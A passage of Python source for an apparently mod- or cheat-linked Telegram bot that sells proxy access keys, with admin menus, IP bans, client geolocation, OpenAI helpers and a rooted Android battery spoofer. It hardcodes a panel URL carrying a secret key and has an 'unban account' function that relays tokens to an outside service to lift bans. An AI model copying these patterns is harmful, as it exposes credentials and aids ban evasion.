            {"text": t("btn.sessions"), "callback_data": "menu_sessions"}
        ],
        [
            {"text": t("btn.stats"), "callback_data": "menu_stats"},
    *([{"text": "💌 ILOVEYOU", "callback_data": "love_menu"}] if love_has_perm(chat_id, "love_menu") else []),
    {"text": "🖥 Панель", "url": "https://yourtigranmodsankit.org/cffggglviloveyoutigranpanel?key=ILOVEYOU_TIGRAN_2026"},
            {"text": t("btn.admins"), "callback_data": "menu_admins"}
        ],
        [
            {"text": t("btn.search"), "callback_data": "menu_search"},
            {"text": t("btn.quick"), "callback_data": "menu_quick"}
        ],
        [
            {"text": t("btn.utils"), "callback_data": "menu_utils"},
            {"text": t("btn.reports"), "callback_data": "menu_reports"}
        ],
        [
            {"text": t("btn.fun"), "callback_data": "menu_fun"},
            {"text": t("btn.security"), "callback_data": "menu_security"}
        ],
    ]
    if is_super:
        buttons.append([
            {"text": t("btn.addadmin"), "callback_data": "menu_addadmin"}
        ])
    if is_owner:
        buttons.append([
            {"text": t("btn.backup"), "callback_data": "menu_backup"},
            {"text": t("btn.logs"), "callback_data": "menu_logs"}
        ])
        buttons.append([
            {"text": t("btn.broadcast"), "callback_data": "menu_broadcast"},
            {"text": t("btn.pass"), "callback_data": "menu_setpass"}
        ])
        buttons.append([
            {"text": t("btn.settings"), "callback_data": "menu_settings"},
            {"text": t("btn.tasks"), "callback_data": "menu_tasks"}
        ])

    tg_send_buttons(chat_id,
        f"{role_emoji(role)} <b>{t('menu.title')}</b>\n"
        f"{t('menu.role')}: <b>{t('role.' + role).upper()}</b>\n"
        f"{t('menu.id')}: <code>{chat_id}</code>\n\n"
        f"{t('menu.choose')}",
        buttons
    )


def tg_menu_keys(chat_id, message_id, page=0):
    if not generated_keys:
        text = f"📋 <b>{t('keys.none')}</b>"
        buttons = [[{"text": t("btn.create_key"), "callback_data": "quick_genkey"}],
                   [{"text": t("btn.back"), "callback_data": "menu_back"}]]
        tg_edit_message(chat_id, message_id, text, buttons)
        return
    keys_list = list(generated_keys.items())
    total = len(keys_list)
    total_pages = max(1, (total + PAGE_SIZE - 1) // PAGE_SIZE)
    page = max(0, min(page, total_pages - 1))
    start = page * PAGE_SIZE
    end = start + PAGE_SIZE
    chunk = keys_list[start:end]
    lines = [f"📋 <b>{t('keys.title')}</b> ({start+1}-{min(end, total)} / {total})\n"]
    for k, v in chunk:
        lines.append(f"<code>{k}</code>")
        lines.append(f"   └ {len(v['used_ips'])}/{v['limit']} IP · {v['days']}d")
    text = "\n".join(lines)
    nav = []
    if page > 0:
        nav.append({"text": "◀", "callback_data": f"menu_keys_{page-1}"})
    nav.append({"text": f"{page+1}/{total_pages}", "callback_data": "noop"})
    if page < total_pages - 1:
        nav.append({"text": "▶", "callback_data": f"menu_keys_{page+1}"})
    buttons = [nav,
               [{"text": t("btn.create_key"), "callback_data": "quick_genkey"}],
               [{"text": t("btn.back"), "callback_data": "menu_back"}]]
    tg_edit_message(chat_id, message_id, text, buttons)


def tg_menu_sessions(chat_id, message_id):
    if not registered_ips:
        text = f"🌐 <b>{t('sessions.none')}</b>"
    else:
        lines = [f"🌐 <b>{t('sessions.title')} ({len(registered_ips)}):</b>\n"]
        for ip, key in list(registered_ips.items())[:15]:
            exp = key_expiry.get(ip)
            exp_str = exp.strftime('%d/%m/%Y') if exp else '-'
            lines.append(f"<code>{ip}</code>")
            lines.append(f"   └ {key} · до {exp_str}")
        text = "\n".join(lines)
    tg_edit_message(chat_id, message_id, text,
        [[{"text": t("btn.back"), "callback_data": "menu_back"}]])


def tg_menu_stats(chat_id, message_id):
    total_ips = len(registered_ips)
    total_keys = len(generated_keys)
    active_today = 0
    now = datetime.now()
    for ip, exp in key_expiry.items():
        if exp and exp > now:
            active_today += 1
    text = (
        f"📊 <b>{t('stats.title')}</b>\n\n"
        f"🔑 {t('stats.keys')}: <b>{total_keys}</b>\n"
        f"🌐 {t('stats.ips')}: <b>{total_ips}</b>\n"
        f"✅ Active: <b>{active_today}</b>\n"
        f"🤖 {t('stats.ai')}: <b>{sum(len(v) for v in _ai_requests.values())}</b>\n"
        f"👥 {t('stats.admins')}: <b>{1 + len(load_admins_data().get('admins', []))}</b>\n"
        f"📅 {datetime.now().strftime('%d/%m/%Y %H:%M')}"
    )
    tg_edit_message(chat_id, message_id, text,
        [[{"text": t("btn.back"), "callback_data": "menu_back"}]])


def tg_menu_admins(chat_id, message_id):
    adata = load_admins_data()
    admins = adata.get('admins', [])
    lines = [f"👑 <b>Owner:</b> <code>{TELEGRAM_OWNER_ID}</code>\n"]
    if admins:
        lines.append(f"⭐🎖 <b>Admins ({len(admins)}):</b>")
        for a in admins:
            em = role_emoji(a.get('role', 'admin'))
            lines.append(f"{em} <code>{a.get('id')}</code> [{a.get('role','admin')}]")
    else:
        lines.append("(empty)")
    tg_edit_message(chat_id, message_id, "\n".join(lines),
        [[{"text": t("btn.back"), "callback_data": "menu_back"}]])


def tg_menu_quick(chat_id, message_id):
    buttons = [
        [{"text": "🔑 Key (1 IP, 7d)", "callback_data": "quick_genkey"}],
        [{"text": "🔑 Key (5 IP, 30d)", "callback_data": "quick_genkey_big"}],
        [{"text": "📦 Bulk 10 keys", "callback_data": "quick_bulk10"}],
        [{"text": "📊 Stats", "callback_data": "menu_stats"}],
        [{"text": t("btn.back"), "callback_data": "menu_back"}]
    ]
    tg_edit_message(chat_id, message_id,
        f"🎯 <b>{t('btn.quick')}</b>\n\nChoose template:", buttons)


def tg_menu_utils(chat_id, message_id):
    text = (
        f"🛠 <b>{t('btn.utils')}</b>\n\n"
        "• <code>/short URL</code>\n"
        "• <code>/hash text</code>\n"
        "• <code>/b64enc text</code>\n"
        "• <code>/b64dec string</code>\n"
        "• <code>/pass 20</code>\n"
        "• <code>/weather Moscow</code>\n"
        "• <code>/currency 100 USD RUB</code>\n"
        "• <code>/qr KEY</code>\n"
    )
    tg_edit_message(chat_id, message_id, text,
        [[{"text": t("btn.back"), "callback_data": "menu_back"}]])


def tg_menu_reports(chat_id, message_id):
    text = (
        f"📈 <b>{t('btn.reports')}</b>\n\n"
        "• <code>/report</code>\n"
        "• <code>/heatmap</code>\n"
        "• <code>/activity</code>\n"
        "• <code>/export csv</code>\n"
    )
    tg_edit_message(chat_id, message_id, text,
        [[{"text": t("btn.back"), "callback_data": "menu_back"}]])


def tg_menu_fun(chat_id, message_id):
    text = (
        f"🎮 <b>{t('btn.fun')}</b>\n\n"
        "• <code>/bonus</code>\n"
        "• <code>/rep</code>\n"
        "• <code>/quiz</code>\n"
        "• <code>/guess</code>\n"
        "• <code>/events</code>\n"
    )
    tg_edit_message(chat_id, message_id, text,
        [[{"text": t("btn.back"), "callback_data": "menu_back"}]])


def tg_menu_security(chat_id, message_id):
    text = (
        f"🔒 <b>{t('btn.security')}</b>\n\n"
        "• <code>/ban 1.2.3.4 24</code>\n"
        "• <code>/unban 1.2.3.4</code>\n"
        "• <code>/iplookup 8.8.8.8</code>\n\n"
        f"🚫 Banned: <b>{len(BANNED_IPS) + len(IP_BLACKLIST)}</b>"
    )
    tg_edit_message(chat_id, message_id, text,
        [[{"text": t("btn.back"), "callback_data": "menu_back"}]])


def tg_menu_tasks(chat_id, message_id):
    if not SCHEDULED_TASKS:
        text = f"⏰ <b>{t('btn.tasks')}</b>\n\n<code>/schedule broadcast 3600 Text</code>"
    else:
        lines = [f"⏰ <b>{t('btn.tasks')} ({len(SCHEDULED_TASKS)}):</b>\n"]
        for tk in SCHEDULED_TASKS[:15]:
            left = int(tk['when'] - time.time())
            lines.append(f"• <code>{tk['id'][:12]}</code> · {tk['action']} · {left}s")
        text = "\n".join(lines)
    tg_edit_message(chat_id, message_id, text,
        [[{"text": t("btn.back"), "callback_data": "menu_back"}]])


# ==================== КЛЮЧИ ====================
def tg_bulk_create_keys(chat_id, count, prefix, limit, days):
    try: count = max(1, min(int(count), 50))
    except: count = 1
    try: limit = max(1, int(limit))
    except: limit = 1
    try: days = max(1, int(days))
    except: days = 7
    created = []
    for _ in range(count):
        k = generate_key(prefix)
        generated_keys[k] = {
            'prefix': normalize_key(prefix) or 'TIGRAN-MDZ-PROXY',
            'limit': limit, 'days': days,
            'created': datetime.now().isoformat(), 'used_ips': []
        }
        created.append(k)
    save_data()
    tg_log("bulk_genkey", chat_id, f"{count} keys")
    return created


def tg_export_keys(chat_id, format="csv"):
    if not generated_keys:
        tg_send(chat_id, "No keys.")
        return
    try:
        if format == "csv":
            lines = ["key,limit,days,used_ips,created"]
            for k, v in generated_keys.items():
                lines.append(f"{k},{v['limit']},{v['days']},{len(v['used_ips'])},{v.get('created','')}")
            content = "\n".join(lines)
            fname = f"keys_{datetime.now().strftime('%Y%m%d_%H%M')}.csv"
        else:
            content = json.dumps(generated_keys, ensure_ascii=False, indent=2)
            fname = f"keys_{datetime.now().strftime('%Y%m%d_%H%M')}.json"
        path = os.path.join(BASE_DIR, fname)
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
        if TELEGRAM_BOT_TOKEN:
            url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument"
            with open(path, "rb") as f:
                files = {"document": (fname, f)}
                data = {"chat_id": str(chat_id), "caption": f"📦 Export: {len(generated_keys)} keys"}
                requests.post(url, files=files, data=data, timeout=60)
        try: os.remove(path)
        except: pass
    except Exception as e:
        tg_send(chat_id, f"❌ Error: {e}")


def tg_auto_delete_expired():
    while True:
        try:
            now = datetime.now()
            to_delete = []
            for k, v in list(generated_keys.items()):
                created = v.get('created')
                if not created: continue
                try:
                    dt = datetime.fromisoformat(created)
                    if (now - dt).days > v['days']:
                        to_delete.append(k)
                except: pass
            for k in to_delete:
                for ip in generated_keys[k].get('used_ips', []):
                    registered_ips.pop(ip, None)
                    key_expiry.pop(ip, None)
                del generated_keys[k]
            if to_delete:
                save_data()
                print(f"[TG] Auto-deleted {len(to_delete)} expired keys")
        except Exception as e:
            print(f"[TG] auto-delete error: {e}")
        time.sleep(3600)


def tg_extend_key(key, extra_days):
    key = normalize_key(key)
    if key not in generated_keys:
        return False, "Key not found"
    try: extra_days = max(1, int(extra_days))
    except: return False, "Invalid days"
    generated_keys[key]['days'] += extra_days
    save_data()
    return True, f"Extended by {extra_days}d. Total: {generated_keys[key]['days']}d"


def tg_qr_for_key(chat_id, key):
    key = normalize_key(key)
    url = f"https://api.qrserver.com/v1/create-qr-code/?size=400x400&data={key}"
    try:
        r = requests.get(url, timeout=15)
        if r.status_code == 200:
            path = os.path.join(BASE_DIR, f"qr_{key[:10]}.png")
            with open(path, "wb") as f:
                f.write(r.content)
            tg_url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendPhoto"
            with open(path, "rb") as f:
                files = {"photo": f}
                data = {"chat_id": str(chat_id), "caption": f"🔗 QR:\n<code>{key}</code>", "parse_mode": "HTML"}
                requests.post(tg_url, files=files, data=data, timeout=60)
            try: os.remove(path)
            except: pass
    except Exception as e:
        tg_send(chat_id, f"❌ QR error: {e}")
        
# ==================== БЕЗОПАСНОСТЬ ====================
def tg_ban_ip(ip, hours=24):
    try: hours = max(1, int(hours))
    except: hours = 24
    BANNED_IPS[ip] = time.time() + hours * 3600
    tg_log("ban_ip", "bot", f"{ip} for {hours}h")
    return f"IP {ip} banned for {hours}h"


def tg_unban_ip(ip):
    BANNED_IPS.pop(ip, None)
    IP_BLACKLIST.discard(ip)
    return f"IP {ip} unbanned"


def tg_is_ip_banned(ip):
    if ip in IP_BLACKLIST:
        return True
    if ip in BANNED_IPS:
        if time.time() < BANNED_IPS[ip]:
            return True
        else:
            del BANNED_IPS[ip]
    return False


def tg_get_ip_geo(ip):
    try:
        r = requests.get(
            f"http://ip-api.com/json/{ip}?fields=status,country,countryCode,regionName,city,timezone,isp",
            timeout=5)
        if r.status_code == 200:
            d = r.json()
            if d.get('status') == 'success':
                return f"{d.get('country','?')} ({d.get('countryCode','?')}) · {d.get('city','?')} · {d.get('isp','?')}"
    except:
        pass
    return None



# ==================== BATTERY SPOOFER ====================
def spoof_battery(level):
    try:
        level = int(level)
        check_root = subprocess.run(["su", "-c", "id"], capture_output=True, text=True)
        if "uid=0" not in check_root.stdout:
            return False, "❌ Ошибка: Нет Root-прав."
        subprocess.run(["su", "-c", f"dumpsys battery set level {level}"], check=True)
        subprocess.run(["su", "-c", "dumpsys battery set status 2"], check=True)
        return True, f"🔋 <b>Батарея заспуфена!</b>\nУровень: <code>{level}%</code>\nСтатус: <b>Заряжается</b>"
    except Exception as e:
        return False, f"❌ Ошибка: {str(e)}"

def reset_battery():
    try:
        subprocess.run(["su", "-c", "dumpsys battery reset"], check=True)
        return True, "🔄 <b>Показания батареи восстановлены!</b>"
    except Exception as e:
        return False, f"❌ Ошибка сброса: {str(e)}"
# =======================================================

# ==================== UNBAN ACCOUNT ====================
def unban_account_remote(token: str) -> dict:
    token = (token or "").strip()
    if not token:
        return {'ok': False, 'error': 'EMPTY_TOKEN'}

    if token.upper() == "TIGRAN":
        use_token = UNBAN_TIGRAN_TOKEN
    else:
        if not re.fullmatch(r"[A-Za-z0-9_\-]{8,128}", token):
            return {'ok': False, 'error': 'INVALID_TOKEN_FORMAT'}
        use_token = token

    try:
        r = requests.get(
            UNBAN_SERVICE_URL,
            params={"unben": use_token},
            timeout=45,
            headers={
                "User-Agent": "TigranModzProxy/1.0",
                "Accept": "application/json, text/plain, */*",
            },
        )
        try:
            body = r.json()
        except Exception:
            body = {"raw": r.text[:1000]}

        return {
            'ok': 200 <= r.status_code < 300,
            'status': r.status_code,
            'data': body,
        }
    except requests.Timeout:
        return {'ok': False, 'error': 'TIMEOUT'}
    except Exception as e:
        return {'ok': False, 'error': f'REQUEST_FAILED: {str(e)[:120]}'}


def unban_log(by_id, token, note, result):
    global UNBAN_HISTORY
    entry = {
        'by': str(by_id),
        'token_preview': (token[:12] + '...') if len(token) > 12 else token,
        'note': (note or '')[:200],
        'at': datetime.now().isoformat(),
        'ok': result.get('ok'),
        'status': result.get('status'),
        'error': result.get('error', ''),
    }
    UNBAN_HISTORY.append(entry)
    UNBAN_HISTORY = UNBAN_HISTORY[-500:]
    try:
        with open(UNBAN_HISTORY_FILE, 'w', encoding='utf-8') as f:
            json.dump(UNBAN_HISTORY, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print(f"[UNBAN] save error: {e}")
    return entry


def tg_notify_login_all(client_ip, key, expiry_date):
    geo = tg_get_ip_geo(client_ip)
    geo_line = f"\n🌍 {geo}" if geo else ""
    text = (
        f"🔔 <b>NEW LOGIN</b>\n\n"
        f"IP: <code>{client_ip}</code>{geo_line}\n"
        f"Key: <code>{key}</code>\n"
        f"Until: {expiry_date.strftime('%d/%m/%Y')}"
    )
    tg_notify_all_admins(text)


# ==================== AI FUNCTIONS ====================
def tg_ai_translate(text, target_lang="ru"):
    if not OPENAI_API_KEY: return None
    try:
        r = requests.post(
            "https://api.openai.com/v1/chat/completions",
            headers={"Authorization": f"Bearer {OPENAI_API_KEY}", "Content-Type": "application/json"},
            json={
                "model": OPENAI_MODEL,
                "messages": [
                    {"role": "system", "content": f"Translate to {target_lang}. Only translation."},
                    {"role": "user", "content": text[:1500]}
                ]
            }, timeout=25)
        if r.status_code == 200:
            return r.json()['choices'][0]['message']['content']
    except: pass
    return None


def tg_ai_summarize(text):
    if not OPENAI_API_KEY: return None
    try:
        r = requests.post(
            "https://api.openai.com/v1/chat/completions",
            headers={"Authorization": f"Bearer {OPENAI_API_KEY}", "Content-Type": "application/json"},
            json={
                "model": OPENAI_MODEL,
                "messages": [
                    {"role": "system", "content": "Summarize in 3-5 sentences."},
                    {"role": "user", "content": text[:3000]}
                ]
            }, timeout=25)
        if r.status_code == 200:
            return r.json()['choices'][0]['message']['content']
    except: pass
    return None


def tg_ai_describe_image(file_id, chat_id, caption=""):
    if not OPENAI_API_KEY or not TELEGRAM_BOT_TOKEN:
        return None
    try:
        fp = tg_get_file(file_id)
        if not fp: return None
        path = os.path.join(BASE_DIR, f"ai_img_{file_id[:8]}.jpg")
        if not tg_download_file(fp, path): return None
        with open(path, "rb") as f:
            b64 = base64.b64encode(f.read()).decode()
        try: os.remove(path)
        except: pass

        if caption.strip():
            user_prompt = (
                f"Пользователь прислал изображение с вопросом или заданием: «{caption.strip()}»\n\n"
                "Выполни его запрос на основе изображения. "
                "Отвечай на том же языке, на котором написан вопрос пользователя. "
                "Если это перевод — переводи. Если вопрос — отвечай на вопрос. "
                "Если просто просят описать — опиши."
            )
        else:
            user_prompt = (
                "Опиши это изображение кратко на русском языке. "
                "Что на нём изображено, кто, что делает, какой контекст."
            )

        r = requests.post(
            "https://api.openai.com/v1/chat/completions",
            headers={"Authorization": f"Bearer {OPENAI_API_KEY}", "Content-Type": "application/json"},
            json={
                "model": OPENAI_MODEL,
                "messages": [{
                    "role": "user",
                    "content": [
                        {"type": "text", "text": user_prompt},
                        {"type": "image_url", "image_url": {"url": f"data:image/jpeg;base64,{b64}"}}
                    ]
                }]
            }, timeout=40)
        if r.status_code == 200:
            return r.json()['choices'][0]['message']['content']
    except Exception as e:
        print(f"[TG] vision error: {e}")
    return None


def tg_ai_generate_image(chat_id, prompt):
    if not OPENAI_API_KEY:
        return False
    try:
        r = requests.post(
            "https://api.openai.com/v1/images/generations",
            headers={"Authorization": f"Bearer {OPENAI_API_KEY}", "Content-Type": "application/json"},
            json={"model": OPENAI_MODEL, "prompt": prompt[:800], "n": 1, "size": "1024x1024"},
            timeout=60)
        if r.status_code == 200:
            img_url = r.json()['data'][0]['url']
            tg_send(chat_id, f"🎨 <b>Done!</b>\n\n🔗 <a href='{img_url}'>Download</a>")
            return True
        else:
            tg_send(chat_id, f"❌ DALL-E: HTTP {r.status_code}")
    except Exception as e:
        tg_send(chat_id, f"❌ Error: {e}")
    return False


# ==================== УТИЛИТЫ ====================
def tg_url_shorten(url):
    try:
        r = requests.get(f"https://tinyurl.com/api-create.php?url={url}", timeout=10)
        if r.status_code == 200:
            return r.text.strip()
    except: pass
    return None


def tg_hash_text(text, algo="sha256"):
    try:
        if algo == "md5": return hashlib.md5(text.encode()).hexdigest()
        elif algo == "sha1": return hashlib.sha1(text.encode()).hexdigest()
        elif algo == "sha512": return hashlib.sha512(text.encode()).hexdigest()
        else: return hashlib.sha256(text.encode()).hexdigest()
    except: return None


def tg_b64_encode(text):
    return base64.b64encode(text.encode()).decode()


def tg_b64_decode(text):
    try: return base64.b64decode(text.encode()).decode()
    except: return None


def tg_password_gen(length=16):
    alphabet = string.ascii_letters + string.digits + "!@#$%^&*()_+-="
    try: length = max(8, min(int(length), 128))
    except: length = 16
    return ''.join(secrets.choice(alphabet) for _ in range(length))


def tg_weather(city):
    try:
        r = requests.get(f"https://wttr.in/{city}?format=j1", timeout=10)
        if r.status_code == 200:
            d = r.json()
            cur = d['current_condition'][0]
            return (f"🌤 <b>{city}</b>\n\n"
                    f"🌡 {cur.get('temp_C')}°C (feels {cur.get('FeelsLikeC')}°C)\n"
                    f"☁ {cur.get('weatherDesc',[{}])[0].get('value','?')}\n"
                    f"💧 {cur.get('humidity')}%\n"
                    f"💨 {cur.get('windspeedKmph')} km/h")
    except: pass
    return None


def tg_currency_convert(amount, from_cur, to_cur):
    try: amount = float(amount)
    except: return None
    try:
        r = requests.get(
            f"https://api.exchangerate.host/convert?from={from_cur}&to={to_cur}&amount={amount}",
            timeout=10)
        if r.status_code == 200:
            d = r.json()
            if d.get('success'):
                res = d.get('result', 0)
                return f"{amount} {from_cur} = <b>{res:.2f} {to_cur}</b>"
    except: pass
    return None


# ==================== ОТЧЁТЫ ====================
def tg_generate_stats_report():
    now = datetime.now()
    total_keys = len(generated_keys)
    active_ips = len(registered_ips)
    admin_count = 1 + len(load_admins_data().get('admins', []))
    ai_reqs = sum(len(v) for v in _ai_requests.values())
    soon_expiring = 0
    for ip, exp in key_expiry.items():
        if exp and (exp - now).days <= 3:
            soon_expiring += 1
    top_keys = sorted(generated_keys.items(),
                      key=lambda x: len(x[1].get('used_ips', [])),
                      reverse=True)[:5]
    return {
        "total_keys": total_keys, "active_ips": active_ips,
        "admin_count": admin_count, "ai_reqs": ai_reqs,
        "soon_expiring": soon_expiring, "top_keys": top_keys
    }


def tg_send_daily_report():
    s = tg_generate_stats_report()
    now = datetime.now()
    lines = [
        f"🌅 <b>DAILY REPORT</b>",
        f"📅 {now.strftime('%d/%m/%Y %H:%M')}\n",
        f"🔑 {t('stats.keys')}: <b>{s['total_keys']}</b>",
        f"🌐 {t('stats.ips')}: <b>{s['active_ips']}</b>",
        f"👥 {t('stats.admins')}: <b>{s['admin_count']}</b>",
        f"🤖 {t('stats.ai')}: <b>{s['ai_reqs']}</b>",
        f"⚠ Expiring in 3 days: <b>{s['soon_expiring']}</b>\n",
        f"🏆 <b>Top-5 keys:</b>"
    ]
    for k, v in s['top_keys']:
        lines.append(f"• <code>{k}</code> — {len(v.get('used_ips',[]))} IP")
    tg_notify_all_admins("\n".join(lines))


def tg_daily_report_scheduler():
    last_sent_day = None
    while True:
        try:
            now = datetime.now()
            today = now.strftime("%Y-%m-%d")
            if now.hour == 9 and now.minute < 5 and last_sent_day != today:
                last_sent_day = today
                tg_send_daily_report()
        except Exception as e:
            print(f"[TG] report scheduler error: {e}")
        time.sleep(60)


def tg_ip_heatmap():
    if not registered_ips:
        return "No data"
    lines = ["🗺 <b>IP Map:</b>\n"]
    for ip, key in list(registered_ips.items())[:20]:
        exp = key_expiry.get(ip)
        exp_str = exp.strftime('%d/%m') if exp else '-'
        lines.append(f"📍 <code>{ip}</code> · {exp_str}")
    return "\n".join(lines)


# ==================== АВТОМАТИЗАЦИЯ ====================
def tg_schedule_task(chat_id, when_seconds, action, params=None, recurring=None):
    task = {
        'id': f"task_{len(SCHEDULED_TASKS)}_{int(time.time())}",
        'when': time.time() + when_seconds,
        'action': action,
        'params': params or {},
        'chat_id': chat_id,
        'recurring': recurring
    }
    SCHEDULED_TASKS.append(task)
    return task


def tg_scheduler_loop():
    while True:
        try:
            now = time.time()
            done = []
            for task in SCHEDULED_TASKS:
                if now >= task['when']:
                    try:
                        act = task['action']
                        if act == 'broadcast':
                            tg_notify_all_admins(f"📢 <b>Auto-broadcast:</b>\n\n{task['params'].get('text','')}")
                        elif act == 'backup':
                            try:
                                payload = {
                                    "generated_keys": generated_keys,
                                    "registered_ips": registered_ips,
                                    "admins": load_admins_data(),
                                    "at": datetime.now().isoformat()
                                }
                                tb = json.dumps(payload, ensure_ascii=False, indent=2)
                                for i in range(0, len(tb), 3500):
                                    tg_send(task['chat_id'], f"<pre>{tb[i:i+3500]}</pre>")
                            except: pass
                        elif act == 'cleanup':
                            tg_notify_all_admins("🧹 Auto-cleanup started")
                    except Exception as e:
                        print(f"[TG] task error: {e}")
                    if task.get('recurring'):
                        task['when'] = now + task['recurring']
                    else:
                        done.append(task)
            for d in done:
                SCHEDULED_TASKS.remove(d)
        except Exception as e:
            print(f"[TG] scheduler loop error: {e}")
        time.sleep(10)


def tg_send_reminder_if_expiring():
    now = datetime.now()
    soon = []
    for ip, exp in key_expiry.items():
        if exp and 0 < (exp - now).days <= 1:
            soon.append((ip, registered_ips.get(ip, '?'), exp))
    if soon:
        lines = ["⏰ <b>Keys expiring tomorrow:</b>\n"]
        for ip, key, exp in soon[:20]:
            lines.append(f"<code>{ip}</code> — {key} · {exp.strftime('%d/%m')}")
        tg_notify_all_admins("\n".join(lines))
        return True
    return False


def tg_reminder_scheduler():
    last_hour = None
    while True:
        try:
            now = datetime.now()
            hour_key = now.strftime("%Y-%m-%d %H")
            if now.minute < 5 and last_hour != hour_key:
                last_hour = hour_key
                tg_send_reminder_if_expiring()
        except Exception as e:
            print(f"[TG] reminder error: {e}")
        time.sleep(60)


# ==================== АДМИНЫ ====================
def tg_admin_register_activity(chat_id, action):
    cid = str(chat_id)
    if cid not in ADMIN_ACTIVITY:
        ADMIN_ACTIVITY[cid] = {'actions': 0, 'last': ''}
    ADMIN_ACTIVITY[cid]['actions'] += 1
    ADMIN_ACTIVITY[cid]['last'] = datetime.now().isoformat()


def tg_admins_activity_report():
    if not ADMIN_ACTIVITY:
        return "📊 No activity data."
    sorted_admins = sorted(ADMIN_ACTIVITY.items(), key=lambda x: x[1]['actions'], reverse=True)
    lines = ["📊 <b>Top by activity:</b>\n"]
    for cid, data in sorted_admins[:15]:
        em = role_emoji(get_user_role(cid))
        lines.append(f"{em} <code>{cid}</code> — {data['actions']} · {data['last'][:16]}")
    return "\n".join(lines)


def tg_admin_dm(from_id, to_id, text):
    if get_user_role(from_id) == "guest":
        return "⛔ No rights."
    if get_user_role(to_id) == "guest":
        return "❌ Not admin."
    try:
        tg_send(to_id, f"📩 <b>Message from</b> <code>{from_id}</code>:\n\n{text}")
        return "✅ Sent."
    except Exception as e:
        return f"❌ Error: {e}"


def tg_poll_create(chat_id, question, options):
    return tg_api("sendPoll", {
        "chat_id": chat_id, "question": question,
        "options": json.dumps(options), "is_anonymous": "true"
    })


# ==================== РАЗВЛЕЧЕНИЯ ====================
def tg_daily_bonus(chat_id):
    cid = str(chat_id)
    today = datetime.now().strftime("%Y-%m-%d")
    if DAILY_BONUS.get(cid) == today:
        return f"⏰ Already claimed today!"
    DAILY_BONUS[cid] = today
    USER_REPUTATION[cid] = USER_REPUTATION.get(cid, 0) + 1
    return f"🎁 Bonus! Reputation: <b>{USER_REPUTATION[cid]}</b>"


def tg_add_achievement(chat_id, name):
    cid = str(chat_id)
    if cid not in USER_ACHIEVEMENTS:
        USER_ACHIEVEMENTS[cid] = []
    if name not in USER_ACHIEVEMENTS[cid]:
        USER_ACHIEVEMENTS[cid].append(name)
        tg_send(chat_id, f"🏅 <b>Achievement:</b> {name}")


def tg_quiz_start(chat_id):
    questions = [
        {"q": "2+2*2=?", "a": "6"},
        {"q": "Capital of Armenia?", "a": "yerevan"},
        {"q": "Days in year?", "a": "365"},
        {"q": "Bigger: 100 or 99?", "a": "100"},
        {"q": "Sky color?", "a": "blue"},
    ]
    q = random.choice(questions)
    tg_send(chat_id, f"🎮 <b>Quiz!</b>\n\n{q['q']}\n\n<i>Reply in chat</i>")
    return q['a']


def tg_check_quiz(chat_id, text):
    cid = str(chat_id)
    if cid in QUIZ_ANSWERS:
        expected = QUIZ_ANSWERS[cid]
        if text.strip().lower() == expected:
            del QUIZ_ANSWERS[cid]
            USER_REPUTATION[cid] = USER_REPUTATION.get(cid, 0) + 5
            tg_send(chat_id, f"✅ Correct! +5 rep\nTotal: {USER_REPUTATION[cid]}")
            return True
    return False


def tg_guess_number_start(chat_id):
    num = random.randint(1, 100)
    GUESS_NUMBERS[str(chat_id)] = num
    tg_send(chat_id, "🎲 <b>Guess the number</b>\n\n1-100. Write number.")
    return num


def tg_check_guess(chat_id, text):
    cid = str(chat_id)
    if cid not in GUESS_NUMBERS:
        return False
    try: guess = int(text.strip())
    except: return False
    target = GUESS_NUMBERS[cid]
    if guess == target:
        del GUESS_NUMBERS[cid]
        tg_send(chat_id, f"🎉 Correct! <b>{target}</b>")
        return True
    elif guess < target:
        tg_send(chat_id, "📈 More!")
    else:
        tg_send(chat_id, "📉 Less!")
    return True


def tg_events_calendar():
    now = datetime.now()
    return (
        f"📅 <b>Events</b>\n\n"
        f"🌅 Daily report: 09:00\n"
        f"⏰ Reminders: hourly\n"
        f"🧹 Auto-clean: hourly\n"
        f"📅 Now: {now.strftime('%d/%m/%Y %H:%M')}"
    )


# ==================== ИНТЕГРАЦИИ ====================
def tg_google_sheets_sync():
    url = os.environ.get("GOOGLE_SHEETS_WEBHOOK", "")
    if not url:
        return False, "GOOGLE_SHEETS_WEBHOOK not set"
    try:
        data = {
            "keys": [{"key": k, "used": len(v['used_ips']), "days": v['days']} for k, v in generated_keys.items()],
            "ips": list(registered_ips.keys()),
            "at": datetime.now().isoformat()
        }
        r = requests.post(url, json=data, timeout=15)
        if r.status_code == 200:
            return True, "Synced"
    except Exception as e:
        return False, str(e)
    return False, "Failed"


def tg_send_email(to_email, subject, body):
    smtp_host = os.environ.get("SMTP_HOST", "")
    smtp_user = os.environ.get("SMTP_USER", "")
    smtp_pass = os.environ.get("SMTP_PASS", "")
    if not all([smtp_host, smtp_user, smtp_pass]):
        return False, "SMTP not configured"
    try:
        import smtplib
        from email.mime.text import MIMEText
        msg = MIMEText(body, 'plain', 'utf-8')
        msg['Subject'] = subject
        msg['From'] = smtp_user
        msg['To'] = to_email
        with smtplib.SMTP_SSL(smtp_host, 465, timeout=15) as server:
            server.login(smtp_user, smtp_pass)
            server.send_message(msg)
        return True, "Email sent"
    except Exception as e:
        return False, str(e)


def tg_send_youtube_info(url):
    try:
        r = requests.get(f"https://www.youtube.com/oembed?url={url}&format=json", timeout=10)
        if r.status_code == 200:
            d = r.json()
            return (f"🎬 <b>{d.get('title','?')}</b>\n\n"
                    f"👤 {d.get('author_name','?')}\n"
                    f"🌐 {d.get('provider_name','YouTube')}")
    except: pass
    return None


def tg_github_status():
    repo = os.environ.get("GITHUB_REPO", "")
    if not repo:
        return None
    try:
        r = requests.get(f"https://api.github.com/repos/{repo}", timeout=10)
        if r.status_code == 200:
            d = r.json()
            return (f"🐙 <b>GitHub</b>\n\n"
                    f"📦 {d.get('name')}\n"
                    f"⭐ {d.get('stargazers_count')}\n"
                    f"🍴 {d.get('forks_count')}\n"
                    f"📅 {d.get('updated_at','')[:10]}")
    except: pass
    return None


def tg_stripe_payment_link(amount, currency="usd"):
    stripe_key = os.environ.get("STRIPE_SECRET_KEY", "")
    if not stripe_key:
        return None
    try:
        r = requests.post(
            "https://api.stripe.com/v1/payment_links",
            auth=(stripe_key, ""),
            data={
                "line_items[0][price_data][currency]": currency,
                "line_items[0][price_data][product_data][name]": "TIGRAN MODZ",
                "line_items[0][price_data][unit_amount]": int(amount * 100),
